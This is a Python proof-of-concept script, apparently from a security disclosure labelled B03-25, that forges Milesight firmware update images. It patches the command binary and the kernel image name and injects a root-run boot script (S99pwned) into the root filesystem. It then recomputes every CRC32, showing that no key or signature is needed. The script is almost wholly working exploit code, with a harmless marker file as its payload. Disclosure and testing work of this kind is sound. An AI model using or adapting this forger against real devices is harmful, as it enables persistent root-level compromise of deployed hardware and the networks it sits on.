#!/usr/bin/env python3
"""Build attacker-forged MSF images from the vendor image (B03-25, Milesight 78.9.0.19-r9).

  forge_poc.py <vendor_image> <outdir>

Writes into <outdir>:
  tampered-norestamp.bin  - only the `cmd` partition ELF is patched; header CRC32 left stale
                            (what the device rejects: "check_img_crc cmd failed")
  forged-crc-only.bin     - `cmd` ELF patched, `ker` uImage name patched (uImage header CRC
                            recomputed), rootfs tar gains /etc/init.d/S99pwned (mode 0755,
                            root) and is re-gzipped; every header CRC32 is restamped with
                            poc/msf_tool.py -> no key, no signature needed.
Only Python stdlib is used; the vendor image is opened read-only.
"""
import gzip
import hashlib
import io
import pathlib
import struct
import sys
import tarfile
import time
import zlib

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))
import msf_tool  # noqa: E402

MARK_CMD = b"PWNED-B03-25 forged cmd ELF"      # replaces the 30-byte version banner string
MARK_KER = b"Linux-4.19.148-PWNED-B03-25"
INIT_NAME = "etc_Model/etc_EMMC_EVB/init.d/S99pwned"
INIT_BODY = b"""#!/bin/sh
# injected by forge_poc.py (B03-25) - runs as root from rcS on every boot
echo "PWNED-B03-25: attacker firmware booted $(date)" >> /etc/pwned.marker
"""


def patch_cmd(blob):
    needle = b"Milesight update version: %s "
    assert blob.count(needle) == 1, "cmd string not found"
    i = blob.index(needle)
    new = MARK_CMD.ljust(len(needle), b"\x00")
    out = blob[:i] + new + blob[i + len(needle):]
    assert len(out) == len(blob)
    return out


def patch_ker(blob):
    assert blob[:4] == b"\x27\x05\x19\x56", "not a uImage"
    old_name = blob[32:64].rstrip(b"\x00")
    hdr = bytearray(blob[:64])
    struct.pack_into(">I", hdr, 4, 0)
    hdr[32:64] = MARK_KER.ljust(32, b"\x00")
    crc = zlib.crc32(bytes(hdr)) & 0xFFFFFFFF
    struct.pack_into(">I", hdr, 4, crc)
    return bytes(hdr) + blob[64:], old_name


def tar_member(name, data, mode):
    h = bytearray(512)
    nm = name.encode()
    h[0:len(nm)] = nm
    h[100:108] = ("%07o\x00" % mode).encode()
    h[108:116] = b"0000000\x00"
    h[116:124] = b"0000000\x00"
    h[124:136] = ("%011o\x00" % len(data)).encode()
    h[136:148] = b"00000000000\x00"                 # mtime 0
    h[148:156] = b" " * 8
    h[156] = 0x30
    h[257:263] = b"ustar\x00"
    h[263:265] = b"00"
    h[265:297] = b"root\x00".ljust(32, b"\x00")
    h[297:329] = b"root\x00".ljust(32, b"\x00")
    h[148:156] = ("%06o\x00 " % sum(h)).encode()      # ustar checksum = byte sum
    return bytes(h) + data + b"\x00" * (-len(data) % 512)


def patch_fs(blob, out_path):
    """append INIT_NAME to the rootfs tar and stream the result back through gzip"""
    d = zlib.decompressobj(31)                      # fs slot is 0xFF-padded past the gzip stream
    raw = d.decompress(blob)
    assert d.eof and len(raw) % 512 == 0
    last = len(raw)
    while last > 0 and raw[last - 512:last] == b"\x00" * 512:
        last -= 512
    body = raw[:last] + tar_member(INIT_NAME, INIT_BODY, 0o755)
    body += b"\x00" * (1024 + (-len(body) - 1024) % 10240)   # end-of-archive + record padding
    c = zlib.compressobj(6, zlib.DEFLATED, 31)
    n = 0
    with open(out_path, "wb") as f:
        for off in range(0, len(body), 1 << 20):
            chunk = c.compress(body[off:off + (1 << 20)])
            n += f.write(chunk)
        n += f.write(c.flush())
    return n, len(raw), len(body), body


def rebuild(img, parts):
    """lay the (possibly resized) partitions out again from 0x800, 0x800-aligned"""
    out = bytearray(img[:msf_tool.HDR])
    recs = msf_tool.records(img)
    pos = msf_tool.HDR
    for r in recs:
        if r["name"] not in parts:
            continue
        pos = (pos + 0x7FF) & ~0x7FF
        out.extend(b"\x00" * (pos - len(out)))
        blob = parts[r["name"]]
        if isinstance(blob, pathlib.Path):           # big re-gzipped rootfs: stream it in
            with open(blob, "rb") as f:
                while True:
                    chunk = f.read(1 << 20)
                    if not chunk:
                        break
                    out.extend(chunk)
        else:
            out.extend(blob)
        struct.pack_into("<II", out, msf_tool.STRIDE * r["idx"], pos, len(out) - pos)
        pos = len(out)
    return bytes(out)


def main():
    src, outdir = pathlib.Path(sys.argv[1]), pathlib.Path(sys.argv[2])
    outdir.mkdir(parents=True, exist_ok=True)
    img = src.read_bytes()
    recs = msf_tool.records(img)
    off = {r["name"]: (r["offset"], r["size"]) for r in recs if r["name"]}

    def part(name):
        o, n = off[name]
        return img[o:o + n]

    print("vendor image sha256:", hashlib.sha256(img).hexdigest(), flush=True)

    # 1) tampered, CRC left stale: only the cmd partition ELF is patched
    patched_cmd = patch_cmd(part("cmd"))
    stale = {k: part(k) for k in off}
    stale["cmd"] = patched_cmd
    (outdir / "tampered-norestamp.bin").write_bytes(rebuild(img, stale))
    del stale

    # 2) forged: cmd patched, ker uImage name patched, rootfs tar extended, CRCs restamped
    new = {k: part(k) for k in off if k != "fs"}
    new["cmd"] = patched_cmd
    new["ker"], old_name = patch_ker(part("ker"))
    t = time.time()
    gz_path = outdir / "fs.forged.gz"
    new["fs"] = gz_path
    gz_len, raw_len, body_len, body = patch_fs(part("fs"), gz_path)
    print("fs: tar %d -> %d bytes, gzip %d -> %d bytes (%.1fs)" % (
        raw_len, body_len, off["fs"][1], gz_len, time.time() - t), flush=True)
    del body
    print("ker: uImage name %r -> %r" % (old_name, MARK_KER), flush=True)
    forged = bytearray(rebuild(img, new))
    del new, img
    for r in msf_tool.records(forged):
        if r["name"] in off and r["offset"]:
            o, n = struct.unpack_from("<II", forged, msf_tool.STRIDE * r["idx"])
            struct.pack_into("<I", forged, msf_tool.STRIDE * r["idx"] + 0x4C,
                             zlib.crc32(forged[o:o + n]) & 0xFFFFFFFF)
    (outdir / "forged-crc-only.bin").write_bytes(forged)
    gz_path.unlink()
    for name in ("tampered-norestamp.bin", "forged-crc-only.bin"):
        p = outdir / name
        print("%-24s %9d bytes sha256=%s" % (name, p.stat().st_size,
                                            hashlib.sha256(p.read_bytes()).hexdigest()), flush=True)
    recs = {r["name"]: r for r in msf_tool.records(forged)}
    d = zlib.decompressobj(31)
    tf = tarfile.open(fileobj=io.BytesIO(d.decompress(
        forged[recs["fs"]["offset"]:recs["fs"]["offset"] + recs["fs"]["size"]])))
    m = tf.getmember(INIT_NAME)
    print("injected tar member: %s mode=%o size=%d; members in forged rootfs tar: %d" % (
        m.name, m.mode, m.size, len(tf.getmembers())))


if __name__ == "__main__":
    main()
